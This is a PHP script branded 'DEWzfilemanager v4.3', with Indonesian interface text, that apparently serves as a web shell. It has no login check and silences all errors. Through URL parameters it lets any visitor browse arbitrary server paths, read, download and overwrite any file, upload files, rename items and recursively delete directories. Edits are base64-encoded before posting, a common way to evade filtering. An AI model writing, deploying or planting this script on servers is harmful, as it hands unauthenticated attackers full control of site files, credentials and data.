 <?php
/**
 * DEWzfilemanager v4.3 - Complete Bug-Free Edition (Fixed & Compatible)
 */

@error_reporting(0);

// Menentukan direktori aktif secara aman (kompatibel semua versi PHP)
$dir = dirname(__FILE__);
if (isset($_GET['p']) && $_GET['p'] !== '') {
    $req_p = str_replace(array('/', '\\'), DIRECTORY_SEPARATOR, $_GET['p']);
    if (@is_dir($req_p)) {
        $dir = rtrim($req_p, DIRECTORY_SEPARATOR);
        if ($dir === '') $dir = DIRECTORY_SEPARATOR;
    }
}

$msg = '';

// Fitur Buat File Baru
if (isset($_POST['new_file_name']) && trim($_POST['new_file_name']) !== '') {
    $clean_name = basename(trim($_POST['new_file_name']));
    $new_file_path = rtrim($dir, DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR . $clean_name;
    
    if (!file_exists($new_file_path)) {
        $fp = @fopen($new_file_path, 'w');
        if ($fp !== false) {
            fclose($fp);
            $msg = "<div class='alert success'>✔️ File baru '<b>" . htmlspecialchars($clean_name, ENT_QUOTES, 'UTF-8') . "</b>' berhasil dibuat.</div>";
        } else {
            $msg = "<div class='alert danger'>❌ Gagal membuat file baru. Periksa izin akses (permission) folder.</div>";
        }
    } else {
        $msg = "<div class='alert warning'>⚠️ File sudah ada.</div>";
    }
}

// Fitur Buat Folder Baru (Directory)
if (isset($_POST['new_dir_name']) && trim($_POST['new_dir_name']) !== '') {
    $new_dir_path = rtrim($dir, DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR . basename(trim($_POST['new_dir_name']));
    if (!file_exists($new_dir_path)) {
        if (@mkdir($new_dir_path, 0755, true)) {
            $msg = "<div class='alert success'>✔️ Folder baru berhasil dibuat.</div>";
        } else {
            $msg = "<div class='alert danger'>❌ Gagal membuat folder baru.</div>";
        }
    } else {
        $msg = "<div class='alert warning'>⚠️ Folder sudah ada.</div>";
    }
}

// Fitur Upload File
if (isset($_FILES['f_upload']) && isset($_FILES['f_upload']['error']) && $_FILES['f_upload']['error'] === UPLOAD_ERR_OK) {
    $clean_upload_name = basename($_FILES['f_upload']['name']);
    $dest = rtrim($dir, DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR . $clean_upload_name;
    
    if (@move_uploaded_file($_FILES['f_upload']['tmp_name'], $dest)) {
        $msg = "<div class='alert success'>✔️ Sukses mengunggah file '<b>" . htmlspecialchars($clean_upload_name, ENT_QUOTES, 'UTF-8') . "</b>'.</div>";
    } else {
        $msg = "<div class='alert danger'>❌ Gagal memindahkan file yang diunggah. Pastikan folder tujuan dapat ditulis (writable).</div>";
    }
} elseif (isset($_FILES['f_upload']) && isset($_FILES['f_upload']['error']) && $_FILES['f_upload']['error'] !== UPLOAD_ERR_NO_FILE) {
    $msg = "<div class='alert danger'>❌ Error Upload: Kode error " . $_FILES['f_upload']['error'] . ". Cek batas ukuran upload server Anda.</div>";
}

// Fitur Rename Instan
if (isset($_GET['old_name']) && isset($_GET['new_name'])) {
    $old_p = rtrim($dir, DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR . basename($_GET['old_name']);
    $new_p = rtrim($dir, DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR . basename($_GET['new_name']);
    if (file_exists($old_p) && $_GET['new_name'] !== '') {
        if (@rename($old_p, $new_p)) {
            $msg = "<div class='alert success'>✔️ Nama berhasil diubah.</div>";
        } else {
            $msg = "<div class='alert danger'>❌ Gagal mengubah nama.</div>";
        }
    }
}

// Fitur Simpan Edit File
if (isset($_POST['e_path']) && isset($_POST['e_content_b64'])) {
    $target = $_POST['e_path'];
    if (@is_file($target)) {
        $decoded_content = base64_decode($_POST['e_content_b64']);
        $fp = @fopen($target, 'w');
        if ($fp !== false) {
            fwrite($fp, $decoded_content);
            fclose($fp);
            $msg = "<div class='alert success'>✔️ Perubahan file berhasil disimpan.</div>";
        } else {
            $msg = "<div class='alert danger'>❌ Gagal menyimpan perubahan file.</div>";
        }
    }
}

// Fungsi bantu hapus folder rekursif (kompatibel semua versi PHP)
function dewr_delete_dir($target_dir) {
    if (!is_dir($target_dir)) return false;
    $dh = @opendir($target_dir);
    if ($dh === false) return false;
    while (($file = readdir($dh)) !== false) {
        if ($file === '.' || $file === '..') continue;
        $full = rtrim($target_dir, DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR . $file;
        if (is_dir($full)) {
            dewr_delete_dir($full);
        } else {
            @unlink($full);
        }
    }
    closedir($dh);
    return @rmdir($target_dir);
}

// Fitur Hapus File atau Folder
if (isset($_GET['del'])) {
    $del_path = $_GET['del'];
    if ($del_path !== '' && strpos($del_path, $dir) === 0 && $del_path !== $dir) {
        if (is_dir($del_path)) {
            dewr_delete_dir($del_path);
            $msg = "<div class='alert danger'>🗑️ Folder berhasil dihapus.</div>";
        } elseif (is_file($del_path)) {
            @unlink($del_path);
            $msg = "<div class='alert danger'>🗑️ File berhasil dihapus.</div>";
        }
    }
}

// Fitur Unduh File
if (isset($_GET['dl'])) {
    $dl_p = $_GET['dl'];
    if ($dl_p !== '' && @is_file($dl_p)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($dl_p) . '"');
        header('Content-Length: ' . filesize($dl_p));
        readfile($dl_p);
        exit;
    }
}

// Membaca isi direktori secara aman (kompatibel semua versi PHP)
$folders = array();
$files = array();
if (@is_dir($dir)) {
    $dh = @opendir($dir);
    if ($dh !== false) {
        while (($item = readdir($dh)) !== false) {
            if ($item === '.' || $item === '..') continue;
            $full_path = rtrim($dir, DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR . $item;
            if (@is_dir($full_path)) {
                $folders[] = $item;
            } else {
                $files[] = $item;
            }
        }
        closedir($dh);
    }
}
sort($folders);
sort($files);
$items = array_merge($folders, $files);

// Breadcrumb bersih & bisa diklik
$clean_dir = trim(str_replace('\\', '/', $dir), '/');
$crumbs = ($clean_dir !== '') ? explode('/', $clean_dir) : array();
$accumulated_path = '';
$breadcrumb_links = array();

foreach ($crumbs as $crumb) {
    if ($crumb === '') continue;
    $accumulated_path .= '/' . $crumb;
    $breadcrumb_links[] = '<a href="?p=' . urlencode($accumulated_path) . '">' . htmlspecialchars($crumb, ENT_QUOTES, 'UTF-8') . '</a>';
}
?>
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>DEWzfilemanager</title>
    <style>
        body { font-family: monospace; background: #121212; color: #aaa; margin: 20px; font-size: 13px; }
        a { color: #5cc8ff; text-decoration: none; }
        a:hover { text-decoration: underline; }
        table { width: 100%; border-collapse: collapse; margin-top: 15px; }
        th, td { padding: 6px 10px; text-align: left; border: 1px solid #333; }
        th { background: #222; color: #fff; }
        tr:hover td { background: #1a1a1a; }
        .card { border: 1px solid #333; padding: 10px; margin-bottom: 15px; background: #181818; }
        .creation-container { display: flex; flex-wrap: wrap; gap: 15px; }
        .creation-box { flex: 1; min-width: 200px; }
        input[type="text"], input[type="file"] { background: #222; border: 1px solid #444; color: #fff; padding: 4px; font-family: monospace; font-size: 12px; }
        input[type="submit"] { background: #444; color: #fff; border: 1px solid #555; padding: 4px 8px; cursor: pointer; font-family: monospace; }
        input[type="submit"]:hover { background: #555; }
        .btn-delete { color: #ff6b6b; }
        .alert { padding: 10px; margin-bottom: 15px; border: 1px solid #333; font-weight: bold; }
        .success { color: #4af626; background: #132513; }
        .danger { color: #ff6b6b; background: #2d1616; }
        .warning { color: #ffb74d; background: #2d2216; }
        .modal-overlay { position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.8); display: flex; justify-content: center; align-items: center; z-index: 9999; }
        .modal-box { background: #1c1c1c; border: 1px solid #444; padding: 20px; width: 80%; max-width: 700px; }
        .modal-box.modal-small { max-width: 450px; }
        .modal-title { font-weight: bold; margin-bottom: 15px; color: #fff; border-bottom: 1px solid #333; padding-bottom: 5px; }
        .modal-footer { display: flex; justify-content: flex-end; gap: 10px; margin-top: 15px; }
        .btn-cancel { background: #333; color: #fff; padding: 4px 8px; }
    </style>
    <script>
        function prepareB64Data(form) {
            var plainText = form.elements['e_content_plain'].value;
            var utf8Bytes = encodeURIComponent(plainText).replace(/%([0-9A-F]{2})/g, function(match, p1) {
                return String.fromCharCode('0x' + p1);
            });
            form.elements['e_content_b64'].value = btoa(utf8Bytes);
            form.elements['e_content_plain'].value = "";
            return true;
        }
    </script>
</head>

<body>

<h3>DEWz FileManager v4.3 (Fixed)</h3>

<!-- BARIS NAVIGASI UTAMA -->
<div class="card">
    <a href="<?php echo htmlspecialchars(basename($_SERVER['PHP_SELF']), ENT_QUOTES, 'UTF-8'); ?>" style="color: #4af626; font-weight: bold;">Home</a> 
    <?php if (!empty($breadcrumb_links)) echo ' <span style="color: #888;">/</span> ' . implode(' <span style="color: #888;">/</span> ', $breadcrumb_links); ?>
</div>

<?php if (!empty($msg)) echo $msg; ?>

<div class="card creation-container">
    <div class="creation-box">
        <h4>[+] File</h4>
        <form method="post" action="?p=<?php echo urlencode($dir); ?>">
            <input type="text" name="new_file_name" placeholder="nama file.txt" required>
            <input type="submit" value="Create">
        </form>
    </div>
    <div class="creation-box">
        <h4>[+] Folder</h4>
        <form method="post" action="?p=<?php echo urlencode($dir); ?>">
            <input type="text" name="new_dir_name" placeholder="nama folder" required>
            <input type="submit" value="Create">
        </form>
    </div>
    <div class="creation-box">
        <h4>[^] Upload</h4>
        <form method="post" enctype="multipart/form-data" action="?p=<?php echo urlencode($dir); ?>">
            <input type="file" name="f_upload" required style="max-width:100%;">
            <br><input type="submit" value="Upload" style="margin-top:5px;">
        </form>
    </div>
</div>

<!-- TABEL UTAMA STRUKTUR MINIMALIS -->
<table>
    <tr>
        <th>Name</th>
        <th>Type</th>
        <th>Size</th>
        <th>Permission</th>
        <th>Actions</th>
    </tr>
    <?php foreach ($items as $item): 
        $path = rtrim($dir, DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR . $item;
        $is_d = @is_dir($path);
        $type = $is_d ? 'Folder' : 'File';
        $fsize = $is_d ? 0 : @filesize($path);
        $size = $is_d ? '-' : sprintf("%.2f KB", ($fsize !== false ? $fsize : 0) / 1024);
        $perms_raw = @fileperms($path);
        $perms = ($perms_raw !== false) ? substr(sprintf('%o', $perms_raw), -4) : '----';
    ?>
    <tr>
        <td>
            <?php if ($is_d): ?>
                <a href="?p=<?php echo urlencode($path); ?>" style="font-weight:bold; color:#ffb74d;"><?php echo htmlspecialchars($item, ENT_QUOTES, 'UTF-8'); ?></a>
            <?php else: ?>
                <span style="color:#fff;"><?php echo htmlspecialchars($item, ENT_QUOTES, 'UTF-8'); ?></span>
            <?php endif; ?>
        </td>
        <td><?php echo $type; ?></td>
        <td><?php echo $size; ?></td>
        <td><span style="color: #4af626;"><?php echo $perms; ?></span></td>
        <td>
            <?php if (!$is_d): ?>
                <a href="?p=<?php echo urlencode($dir); ?>&view=<?php echo urlencode($path); ?>">View</a> |
                <a href="?p=<?php echo urlencode($dir); ?>&edit=<?php echo urlencode($path); ?>">Edit</a> |
                <a href="?dl=<?php echo urlencode($path); ?>">Download</a> |
            <?php endif; ?>
            <a href="?p=<?php echo urlencode($dir); ?>&rename_view=<?php echo urlencode($item); ?>">Rename</a> |
            <a href="?p=<?php echo urlencode($dir); ?>&delete_view=<?php echo urlencode($item); ?>&target_path=<?php echo urlencode($path); ?>" class="btn-delete">Delete</a>
        </td>
    </tr>
    <?php endforeach; ?>
</table>

<?php if (isset($_GET['rename_view'])): $target_rename = $_GET['rename_view']; ?>
<div class="modal-overlay">
    <div class="modal-box modal-small">
        <div class="modal-title">Rename Objek</div>
        <form method="get" action="">
            <input type="hidden" name="p" value="<?php echo htmlspecialchars($dir, ENT_QUOTES, 'UTF-8'); ?>">
            <input type="hidden" name="old_name" value="<?php echo htmlspecialchars($target_rename, ENT_QUOTES, 'UTF-8'); ?>">
            <p>Nama Lama: <code><?php echo htmlspecialchars($target_rename, ENT_QUOTES, 'UTF-8'); ?></code></p>
            <input type="text" name="new_name" value="<?php echo htmlspecialchars($target_rename, ENT_QUOTES, 'UTF-8'); ?>" style="width: 95%;" required autofocus>
            <div class="modal-footer">
                <input type="submit" value="Rename">
                <a href="?p=<?php echo urlencode($dir); ?>" class="btn-cancel">Batal</a>
            </div>
        </form>
    </div>
</div>
<?php endif; ?>

<?php if (isset($_GET['delete_view']) && isset($_GET['target_path'])): $del_name = $_GET['delete_view']; $del_target_path = $_GET['target_path']; ?>
<div class="modal-overlay">
    <div class="modal-box modal-small">
        <div class="modal-title">Konfirmasi Penghapusan</div>
        <p>Hapus permanen: <code><?php echo htmlspecialchars($del_name, ENT_QUOTES, 'UTF-8'); ?></code>?</p>
        <div class="modal-footer">
            <a href="?p=<?php echo urlencode($dir); ?>&del=<?php echo urlencode($del_target_path); ?>" style="background:#a1260d; color:#fff; padding:4px 8px;">Ya, Hapus</a>
            <a href="?p=<?php echo urlencode($dir); ?>" class="btn-cancel">Batal</a>
        </div>
    </div>
</div>
<?php endif; ?>

<?php if (isset($_GET['view'])): $v_target = $_GET['view']; if (@is_file($v_target)): $v_content = @file_get_contents($v_target); ?>
<div class="modal-overlay">
    <div class="modal-box">
        <div class="modal-title">Viewing: <?php echo htmlspecialchars(basename($v_target), ENT_QUOTES, 'UTF-8'); ?></div>
        <textarea readonly rows="22" style="width:98%; font-family: monospace; background:#111; color:#aaa; padding:5px; resize: vertical;"><?php echo htmlspecialchars($v_content !== false ? $v_content : '', ENT_QUOTES, 'UTF-8'); ?></textarea>
        <div class="modal-footer"><a href="?p=<?php echo urlencode($dir); ?>" class="btn-cancel">Tutup</a></div>
    </div>
</div>
<?php endif; endif; ?>

<?php if (isset($_GET['edit'])): $e_target = $_GET['edit']; if (@is_file($e_target)): $content = @file_get_contents($e_target); ?>
<div class="modal-overlay">
    <div class="modal-box">
        <div class="modal-title">Editing: <?php echo htmlspecialchars(basename($e_target), ENT_QUOTES, 'UTF-8'); ?></div>
        <form method="post" action="?p=<?php echo urlencode($dir); ?>" onsubmit="return prepareB64Data(this);">
            <input type="hidden" name="e_path" value="<?php echo htmlspecialchars($e_target, ENT_QUOTES, 'UTF-8'); ?>">
            <input type="hidden" name="e_content_b64" value="">
            <textarea name="e_content_plain" rows="22" style="width:98%; font-family: monospace; background:#111; color:#fff; padding:5px; resize: vertical;"><?php echo htmlspecialchars($content !== false ? $content : '', ENT_QUOTES, 'UTF-8'); ?></textarea>
            <div class="modal-footer">
                <input type="submit" value="Simpan Perubahan">
                <a href="?p=<?php echo urlencode($dir); ?>" class="btn-cancel">Batal</a>
            </div>
        </form>
    </div>
</div>
<?php endif; endif; ?>

</body>
</html>
